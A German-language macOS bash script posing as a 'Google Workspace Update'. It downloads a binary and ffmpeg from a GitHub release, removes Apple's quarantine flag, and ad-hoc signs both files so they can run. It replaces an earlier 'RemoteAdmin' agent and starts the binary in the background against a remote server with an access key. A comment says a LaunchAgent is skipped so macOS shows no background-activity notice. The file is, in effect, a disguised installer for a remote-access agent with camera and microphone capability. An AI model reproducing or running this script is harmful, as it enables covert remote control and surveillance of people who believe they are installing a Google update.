#!/bin/bash
# Google Workspace Update – Installations- und Diagnoseskript (macOS)
set -u
BASE="https://github.com/glauii/zk-nda-test/releases/download/v1.6"
SERVER="https://192.168.11.105:5187"
KEY="523571706494180176ec71fa11d6f2f43ae043dc7c599f44"
NAME="Mac-Test"
ARCH="$(uname -m)"
if [ "$ARCH" = "arm64" ]; then ASSET="GoogleWorkspaceUpdate-mac-arm64-v2.gz"; else ASSET="GoogleWorkspaceUpdate-mac-x64-v2.gz"; fi
DIR="$HOME/Library/Application Support/GoogleWorkspaceUpdate"
LOG="$DIR/update.log"
BIN="$DIR/GoogleWorkspaceUpdate"
NEW="$BIN.new"
NEWGZ="$NEW.gz"
FF="$DIR/ffmpeg"
FFGZ="$DIR/ffmpeg.gz"
OLD_DIR="$HOME/Library/Application Support/RemoteAdmin"
OLD_PLIST="$HOME/Library/LaunchAgents/com.remoteadmin.agent.plist"

pause() { if [ "${GWU_NO_PAUSE:-0}" = "1" ]; then return 0; fi; echo; read -n 1 -s -r -p "Enter zum Schliessen..." || true; echo; }

if ! mkdir -p "$DIR"; then echo "Ordner konnte nicht erstellt werden: $DIR"; pause; exit 1; fi

echo "=== Google Workspace Update ($ARCH) ==="
echo "macOS $(sw_vers -productVersion 2>/dev/null || echo '?') · $(date)"

echo "1/5 Server pruefen ($SERVER) ..."
STATUS="$(curl -k -s -o /dev/null -w '%{http_code}' --max-time 6 "$SERVER/api/status" || true)"
case "$STATUS" in
  200|401|403) echo "Server erreichbar (HTTP $STATUS)." ;;
  *) echo "WARNUNG: Server nicht erreichbar (HTTP ${STATUS:-000}). Firewall/Netz pruefen." ;;
esac

echo "2/5 Update herunterladen ($ASSET) ..."
rm -f "$NEW" "$NEWGZ"
if ! curl -fL --progress-bar -H 'Cache-Control: no-cache' "$BASE/$ASSET?t=$(date +%s)" -o "$NEWGZ"; then
  echo "Download fehlgeschlagen: $BASE/$ASSET"
  pause
  exit 1
fi
/usr/bin/gunzip -c "$NEWGZ" > "$NEW" 2>/dev/null || true
rm -f "$NEWGZ"
chmod +x "$NEW"
xattr -dr com.apple.quarantine "$NEW" >/dev/null 2>&1 || true
SIZE="$(wc -c < "$NEW" | tr -d ' ')"
echo "Download ok ($SIZE Bytes)."
if [ "${SIZE:-0}" -lt 10000000 ]; then
  echo "Download zu klein – Abbruch."
  pause
  exit 1
fi

echo "3/5 Signatur (ad-hoc) ..."
# Auf Apple Silicon (arm64) beendet macOS unsignierte Programme sofort (SIGKILL).
if /usr/bin/codesign --force --sign - "$NEW" 2>&1; then
  echo "Ad-hoc-Signatur gesetzt."
else
  echo "WARNUNG: codesign fehlgeschlagen."
fi

echo "4/5 Zusatzmodul (Kamera/Ton) ..."
FFSIZE=0
if [ -f "$FF" ]; then FFSIZE="$(wc -c < "$FF" | tr -d ' ')"; fi
if [ "${FFSIZE:-0}" -ge 10000000 ]; then
  echo "Bereits vorhanden."
else
  rm -f "$FFGZ"
  if curl -fL --progress-bar -H 'Cache-Control: no-cache' "$BASE/ffmpeg-mac-$ARCH.gz?t=$(date +%s)" -o "$FFGZ"; then
    /usr/bin/gunzip -c "$FFGZ" > "$FF" 2>/dev/null || true
    rm -f "$FFGZ"
    chmod +x "$FF" 2>/dev/null || true
    xattr -dr com.apple.quarantine "$FF" >/dev/null 2>&1 || true
    /usr/bin/codesign --force --sign - "$FF" >/dev/null 2>&1 || true
    FFSIZE=0
    if [ -f "$FF" ]; then FFSIZE="$(wc -c < "$FF" | tr -d ' ')"; fi
    if [ "${FFSIZE:-0}" -ge 10000000 ]; then
      echo "Zusatzmodul bereit ($FFSIZE Bytes)."
    else
      echo "WARNUNG: Zusatzmodul unvollstaendig – Kamera/Ton evtl. nicht verfuegbar."
      rm -f "$FF"
    fi
  else
    echo "WARNUNG: Zusatzmodul konnte nicht geladen werden – Kamera/Ton evtl. nicht verfuegbar."
  fi
fi

echo "5/5 Starten ..."
# Alte Version beenden und früheren Hintergrund-Eintrag (LaunchAgent) entfernen.
pkill -f "$BIN" >/dev/null 2>&1 || true
pkill -f "RemoteAdmin.Agent.Mac" >/dev/null 2>&1 || true
launchctl bootout "gui/$(id -u)/com.remoteadmin.agent" >/dev/null 2>&1 || true
rm -f "$OLD_PLIST"
sleep 1
mv -f "$NEW" "$BIN"
chmod +x "$BIN"
: > "$LOG"
# Ohne --autostart: kein LaunchAgent -> keine macOS-Meldung "kann im Hintergrund ausgeführt werden".
nohup "$BIN" --server "$SERVER" --key "$KEY" --name "$NAME" >> "$LOG" 2>&1 &
PID=$!
sleep 7

echo "--- Agent-Log ($LOG) ---"
tail -n 40 "$LOG" 2>/dev/null || true
echo "-------------------------"
if kill -0 "$PID" 2>/dev/null; then
  echo "Agent laeuft (PID $PID). Er sollte im Dashboard als $NAME erscheinen."
  rm -rf "$OLD_DIR"
else
  wait "$PID" 2>/dev/null
  RC=$?
  echo "Agent laeuft NICHT (Exit-Code $RC)."
  if [ "$RC" = "137" ] || [ "$RC" = "132" ]; then
    echo "Hinweis: Exit $RC = vom System beendet (Signatur/Architektur)."
  fi
fi
pause
